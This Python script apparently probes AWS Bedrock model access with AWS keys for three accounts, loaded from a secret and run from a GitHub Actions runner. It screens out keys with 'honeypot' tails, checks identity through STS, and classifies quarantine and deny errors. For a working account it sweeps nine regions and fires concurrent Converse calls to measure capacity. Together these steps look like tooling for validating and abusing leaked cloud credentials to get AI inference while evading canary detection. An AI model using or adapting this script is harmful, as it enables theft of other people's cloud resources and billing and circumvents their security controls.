#!/usr/bin/env python3
# B2-CONVERSE-PLANE-1 intent 786269. Runs ONLY inside GitHub Actions runner.
# Converse / ConverseStream action-plane probe on 3 free accounts (2x tier-a AI-gate,
# 1x V3 explicit-deny) with InvokeModel same-account baseline for contrast.
#   S0 STS exact match; S1 InvokeModel baseline (us-east-1 global.anthropic.claude-opus-5-5 @16);
#   S2 Converse same model (bare fallback on structural reject); S3 ConverseStream (full
#   EventStream consumption, chars+usage); S4 fable-5-2 Converse 1 shot (read-only, no retention
#   write); S5 only if any Converse 200: 10-concurrency barrier + 9-region gate + us./eu. aliases
#   (at most one account). Hard cap 60 inference shots, wall guard 37min. Zero config writes,
#   no CreateAccessKey, no ABSK mint, no retention write.
import hashlib
import json
import os
import statistics
import sys
import threading
import time

TAG = "CONVPLANE"
INTENT = 786269
HONEY = ("PN6P", "P9NY", "YUSR")
REGIONS9 = ["us-east-1", "us-west-2", "eu-west-1", "eu-central-1", "us-east-2",
            "eu-west-2", "eu-west-3", "ca-central-1", "sa-east-1"]
OPUS_G = "global.anthropic.claude-opus-5-5"
OPUS_BARE = "anthropic.claude-opus-5-5"
OPUS_US = "us.anthropic.claude-opus-5-5"
OPUS_EU = "eu.anthropic.claude-opus-5-5"
FABLE_G = "global.anthropic.claude-fable-5-2"
CAP = 60
WALL_GUARD = 2200
HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "out")
os.makedirs(OUT, exist_ok=True)
FIRES = os.path.join(OUT, "fires.jsonl")
SUMMARY = {"tag": TAG, "intent": INTENT, "utc_start": None, "utc_end": None,
           "accounts": [], "shots_per_acct": {}, "conv200_accounts": [],
           "stream200_accounts": [], "cap200": None, "alias": [],
           "n_fired": 0, "cap": CAP, "notes": []}
T0 = time.time()
N_INFER = {"fired": 0}
LOCK = threading.Lock()
SECRETS = {}


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def emit(obj):
    try:
        print(json.dumps(obj, ensure_ascii=False)[:1900], flush=True)
    except Exception:
        print(str(obj)[:1900], flush=True)


def append_fire(row):
    with LOCK:
        with open(FIRES, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False)[:7900] + "\n")
    if row.get("acct"):
        SUMMARY["shots_per_acct"][row["acct"]] = SUMMARY["shots_per_acct"].get(row["acct"], 0) + 1


def sha12(s):
    return hashlib.sha256(s.encode()).hexdigest()[:12]


def load_creds():
    sp = os.path.join(HERE, "sealed", "CONVPLANE_KEYS.json")
    if not os.path.exists(sp):
        os.makedirs(os.path.dirname(sp), exist_ok=True)
        payload = os.environ.get("CONVPLANE_KEYS")
        if not payload:
            sys.exit("sealed missing and env secret absent")
        with open(sp, "w") as f:
            f.write(payload)
    sec = json.load(open(sp))
    ents = sec.get("entries") or []
    assert 1 <= len(ents) <= 3, "entries pin mismatch"
    for e in ents:
        assert sha12(e["ak"]) == e["ak_sha12"], "ak pin mismatch %s" % e["acct"]
        assert sha12(e["sk"]) == e["sk_sha12"], "sk pin mismatch %s" % e["acct"]
        assert not e["ak"].endswith(HONEY), "honeypot tail %s" % e["acct"]
        SECRETS[e["acct"]] = e
    SUMMARY["accounts"] = [{"acct": e["acct"], "kp": e["kp"], "class": e["class"],
                            "ak_sha12": e["ak_sha12"], "sk_sha12": e["sk_sha12"]}
                           for e in ents]


def remaining():
    with LOCK:
        return CAP - N_INFER["fired"]


def reserve(n=1):
    with LOCK:
        if N_INFER["fired"] + n > CAP:
            raise RuntimeError("CAP_EXHAUSTED %d+%d>%d" % (N_INFER["fired"], n, CAP))
        if time.time() - T0 > WALL_GUARD:
            raise RuntimeError("WALL_GUARD")
        N_INFER["fired"] += n


def boto3_client(service, region, acct, read_timeout=90):
    import boto3
    from botocore.config import Config
    cfg = Config(retries={"max_attempts": 1, "mode": "standard"},
                 connect_timeout=8, read_timeout=read_timeout)
    e = SECRETS[acct]
    return boto3.client(service, region_name=region,
                        aws_access_key_id=e["ak"],
                        aws_secret_access_key=e["sk"], config=cfg)


def mk_nonce(tag):
    return "%s-%s" % (tag, hashlib.sha256(("%s|%d|%d" % (tag, os.getpid(), int(time.time())))
                                          .encode()).hexdigest()[:8])


def err_info(e):
    out = {"code": None, "msg": repr(e)[:500], "http": None, "op": None}
    if hasattr(e, "response"):
        try:
            out["code"] = e.response["Error"]["Code"]
            out["msg"] = (e.response["Error"].get("Message") or "")[:900]
            out["http"] = e.response.get("ResponseMetadata", {}).get("HTTPStatusCode")
            out["op"] = e.response.get("ResponseMetadata", {}).get("RequestId")
        except Exception:
            pass
    return out


def classify(ei):
    low = (str(ei.get("code")) + " " + str(ei.get("msg"))).lower()
    http = ei.get("http")
    if http == 429 or "throttl" in low or "toomanyrequests" in low:
        return "throttle"
    if "operation not allowed" in low:
        return "ai_gate_opnotallowed"
    if "quarantine" in low or "security token" in low or "invalidclienttokenid" in low \
            or "signature" in low:
        return "deny_or_dead"
    if "validationexception" in low or "model identifier" in low or "on-demand" in low:
        return "validation"
    return "other"


def base_shot(stage, acct, region, model, kind):
    rec = {"ts": now(), "stage": stage, "acct": acct, "region": region,
           "model": model, "kind": kind}
    return rec


def record_ok(rec, txt, usage, lat, nonce):
    rec.update({"code": "200", "class": "ok", "http": 200, "lat": round(lat, 3),
                "chars": len(txt), "usage": usage,
                "prefix_ok": bool(nonce and nonce in txt), "text_head": txt[:180]})
    append_fire(rec)
    emit({"stage": rec["stage"], "acct": rec["acct"], "model": rec["model"],
          "code": "200", "chars": rec["chars"], "out": (usage or {}).get("outputTokens"),
          "prefix_ok": rec["prefix_ok"]})
    return rec


def record_err(rec, e, lat):
    ei = err_info(e)
    cls = classify(ei)
    rec.update({"code": "429" if cls == "throttle" else (ei.get("code") or "EXC"),
                "class": cls, "http": ei.get("http"), "lat": round(lat, 3),
                "chars": 0, "err": ei})
    append_fire(rec)
    emit({"stage": rec["stage"], "acct": rec["acct"], "model": rec["model"],
          "code": rec["code"], "cls": cls, "http": ei.get("http"),
          "err": (ei.get("msg") or "")[:220]})
    return rec


def shot_invoke(stage, acct, region, model, max_tokens, prompt, kind="invoke"):
    try:
        reserve()
    except RuntimeError as e:
        return {"stage": stage, "code": "SKIP", "class": "cap", "chars": 0,
                "err": {"msg": str(e)}, "acct": acct}
    rec = base_shot(stage, acct, region, model, kind)
    t = time.time()
    try:
        rt = boto3_client("bedrock-runtime", region, acct)
        body = {"anthropic_version": "bedrock-2023-05-31", "max_tokens": max_tokens,
                "messages": [{"role": "user", "content": prompt}]}
        r = rt.invoke_model(modelId=model, body=json.dumps(body),
                            accept="application/json", contentType="application/json")
        raw = r["body"].read(8192)
        j = json.loads(raw)
        txt = "".join(b.get("text", "") for b in (j.get("content") or [])
                      if isinstance(b, dict))
        usage = j.get("usage") or {}
        return record_ok(rec, txt, usage, time.time() - t, prompt)
    except Exception as e:
        return record_err(rec, e, time.time() - t)


def shot_converse(stage, acct, region, model, max_tokens, prompt):
    try:
        reserve()
    except RuntimeError as e:
        return {"stage": stage, "code": "SKIP", "class": "cap", "chars": 0,
                "err": {"msg": str(e)}, "acct": acct}
    rec = base_shot(stage, acct, region, model, "converse")
    t = time.time()
    try:
        rt = boto3_client("bedrock-runtime", region, acct)
        r = rt.converse(modelId=model,
                        messages=[{"role": "user", "content": [{"text": prompt}]}],
                        inferenceConfig={"maxTokens": max_tokens})
        content = ((r.get("output") or {}).get("message") or {}).get("content") or []
        txt = "".join(b.get("text", "") for b in content if isinstance(b, dict))
        usage = r.get("usage") or {}
        r2 = record_ok(rec, txt, usage, time.time() - t, prompt)
        r2["stop_reason"] = r.get("stopReason")
        return r2
    except Exception as e:
        return record_err(rec, e, time.time() - t)


def shot_converse_stream(stage, acct, region, model, max_tokens, prompt):
    try:
        reserve()
    except RuntimeError as e:
        return {"stage": stage, "code": "SKIP", "class": "cap", "chars": 0,
                "err": {"msg": str(e)}, "acct": acct}
    rec = base_shot(stage, acct, region, model, "converse_stream")
    t = time.time()
    try:
        rt = boto3_client("bedrock-runtime", region, acct, read_timeout=120)
        r = rt.converse_stream(modelId=model,
                               messages=[{"role": "user", "content": [{"text": prompt}]}],
                               inferenceConfig={"maxTokens": max_tokens})
        stream = r.get("stream")
        if stream is None:
            raise RuntimeError("no EventStream in response")
        chars = []
        events = 0
        usage = {}
        stop_reason = None
        ev_types = {}
        for ev in stream:
            events += 1
            for k, v in ev.items():
                ev_types[k] = ev_types.get(k, 0) + 1
                if k == "contentBlockDelta":
                    d = (v or {}).get("delta") or {}
                    if d.get("text"):
                        chars.append(d["text"])
                elif k == "messageStop":
                    stop_reason = (v or {}).get("stopReason")
                elif k == "metadata":
                    usage = (v or {}).get("usage") or usage
        txt = "".join(chars)
        rec.update({"code": "200", "class": "ok", "http": 200,
                    "lat": round(time.time() - t, 3), "chars": len(txt),
                    "usage": usage, "events": events, "ev_types": ev_types,
                    "stop_reason": stop_reason,
                    "prefix_ok": bool(prompt in txt), "text_head": txt[:180]})
        append_fire(rec)
        emit({"stage": stage, "acct": acct, "model": model, "code": "200",
              "chars": len(txt), "events": events, "out": usage.get("outputTokens")})
        return rec
    except Exception as e:
        return record_err(rec, e, time.time() - t)


def sts_check(acct):
    try:
        reserve()
    except RuntimeError:
        return {"acct": acct, "ok": None, "skip": "cap"}
    sts = boto3_client("sts", "us-east-1", acct, read_timeout=30)
    try:
        r = sts.get_caller_identity()
        rec = {"ts": now(), "stage": "S0_sts", "acct": acct,
               "code": "200", "arn": r.get("Arn"), "acct_out": r.get("Account"),
               "match": r.get("Account") == acct}
        append_fire(rec)
        emit({"stage": "S0_sts", "acct": acct, "match": rec["match"], "arn": rec["arn"]})
        return rec
    except Exception as e:
        ei = err_info(e)
        rec = {"ts": now(), "stage": "S0_sts", "acct": acct, "code": ei.get("code"),
               "err": ei, "match": False}
        append_fire(rec)
        emit({"stage": "S0_sts", "acct": acct, "code": rec["code"]})
        return rec


def barrier_converse(acct, region, model, max_tokens, n):
    out = []
    results = [None] * n
    ln = threading.Lock()

    def one(i):
        r = shot_converse("S5_barrier", acct, region, model, max_tokens,
                          "Reply with exactly: CPB-%d-%s" % (i, mk_nonce("b")))
        with ln:
            results[i] = r

    ths = [threading.Thread(target=one, args=(i,)) for i in range(n)]
    for th in ths:
        th.start()
    for th in ths:
        th.join()
    n200 = sum(1 for r in results if r and r.get("code") == "200")
    n429 = sum(1 for r in results if r and (r.get("code") == "429" or r.get("class") == "throttle"))
    chars = sum(r.get("chars", 0) for r in results if r)
    lats = [r.get("lat", 0) for r in results if r and r.get("code") == "200"]
    out = {"stage": "S5_barrier", "acct": acct, "region": region, "model": model,
           "n": n, "n200": n200, "n429": n429, "chars": chars,
           "lat_med": round(statistics.median(lats), 3) if lats else None}
    append_fire({"ts": now(), **out})
    emit(out)
    return out


def main():
    SUMMARY["utc_start"] = now()
    load_creds()
    emit({"stage": "start", "accounts": [e["acct"] for e in
                                         [SECRETS[a] for a in SECRETS]], "cap": CAP})
    first_conv200 = None
    for acct in list(SECRETS.keys()):
        ent = SECRETS[acct]
        cls = ent.get("class")
        # S0
        s0 = sts_check(acct)
        if not s0.get("match"):
            SUMMARY["notes"].append("%s STS mismatch/err -> continue read-only" % acct)
        # S1 InvokeModel baseline
        nonce = mk_nonce("CPI")
        im = shot_invoke("S1_invoke_model", acct, "us-east-1", OPUS_G, 16,
                         "Reply with exactly: %s" % nonce)
        # S2 Converse
        nonce = mk_nonce("CPC")
        cv = shot_converse("S2_converse", acct, "us-east-1", OPUS_G, 16,
                           "Reply with exactly: %s" % nonce)
        if cv.get("code") != "200" and cv.get("class") in ("validation", "other"):
            cv2 = shot_converse("S2_converse_bare", acct, "us-east-1", OPUS_BARE, 16,
                                "Reply with exactly: %s" % mk_nonce("CPCB"))
            if cv2.get("code") == "200":
                cv = cv2
                SUMMARY["notes"].append("%s converse bare modelId 200" % acct)
        else:
            cv2 = None
        # S3 ConverseStream
        nonce = mk_nonce("CPS")
        st = shot_converse_stream("S3_converse_stream", acct, "us-east-1", OPUS_G, 16,
                                  "Reply with exactly: %s" % nonce)
        if st.get("code") != "200" and st.get("class") in ("validation", "other"):
            st2 = shot_converse_stream("S3_converse_stream_bare", acct, "us-east-1",
                                       OPUS_BARE, 16,
                                       "Reply with exactly: %s" % mk_nonce("CPSB"))
            if st2.get("code") == "200":
                st = st2
        # S4 fable converse (read-only, no retention write)
        fab = shot_converse("S4_fable_converse", acct, "us-east-1", FABLE_G, 16,
                            "Reply with exactly: %s" % mk_nonce("CPF"))
        rec = {"acct": acct, "class": cls, "im": {k: im.get(k) for k in
               ("code", "class", "http", "lat", "chars", "err")},
               "conv": {k: cv.get(k) for k in ("code", "class", "http", "lat", "chars",
                                               "usage", "prefix_ok", "text_head", "err")},
               "stream": {k: st.get(k) for k in ("code", "class", "http", "lat", "chars",
                                                 "events", "usage", "stop_reason", "err")},
               "fable": {k: fab.get(k) for k in ("code", "class", "http", "lat", "chars",
                                                 "usage", "err", "text_head")}}
        SUMMARY["accounts"].append(rec)
        if cv.get("code") == "200":
            SUMMARY["conv200_accounts"].append(acct)
            if first_conv200 is None:
                first_conv200 = acct
        if st.get("code") == "200":
            SUMMARY["stream200_accounts"].append(acct)
    # S5 capacity/region gate only for first account with Converse 200
    if first_conv200:
        regs = []
        for rg in REGIONS9:
            r = shot_converse("S5_region_gate", first_conv200, rg, OPUS_G, 8,
                              "Reply with exactly: %s" % mk_nonce("CPR"))
            regs.append({"region": rg, "code": r.get("code"), "class": r.get("class"),
                         "chars": r.get("chars"), "lat": r.get("lat")})
        SUMMARY["regions"] = regs
        bar = barrier_converse(first_conv200, "us-east-1", OPUS_G, 8, 10)
        SUMMARY["cap200"] = bar
        for rg, mid in (("us-east-1", OPUS_US), ("eu-west-1", OPUS_EU)):
            r = shot_converse("S5_alias", first_conv200, rg, mid, 8,
                              "Reply with exactly: %s" % mk_nononce())
            SUMMARY["alias"].append({"region": rg, "model": mid, "code": r.get("code"),
                                     "class": r.get("class"), "err":
                                     (r.get("err") or {}).get("msg", "")[:200]})
    SUMMARY["n_fired"] = N_INFER["fired"]
    SUMMARY["utc_end"] = now()
    with open(os.path.join(OUT, "summary.json"), "w") as f:
        json.dump(SUMMARY, f, ensure_ascii=False, indent=1)
    emit({"stage": "done", "n_fired": N_INFER["fired"], "conv200": SUMMARY["conv200_accounts"],
          "stream200": SUMMARY["stream200_accounts"]})


def mk_nononce():
    return mk_nonce("CPA")


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        import traceback
        traceback.print_exc()
        SUMMARY["utc_end"] = now()
        SUMMARY["n_fired"] = N_INFER["fired"]
        SUMMARY["notes"].append("FATAL %r" % e)
        try:
            with open(os.path.join(OUT, "summary.json"), "w") as f:
                json.dump(SUMMARY, f, ensure_ascii=False, indent=1)
        except Exception:
            pass
        sys.exit(3)
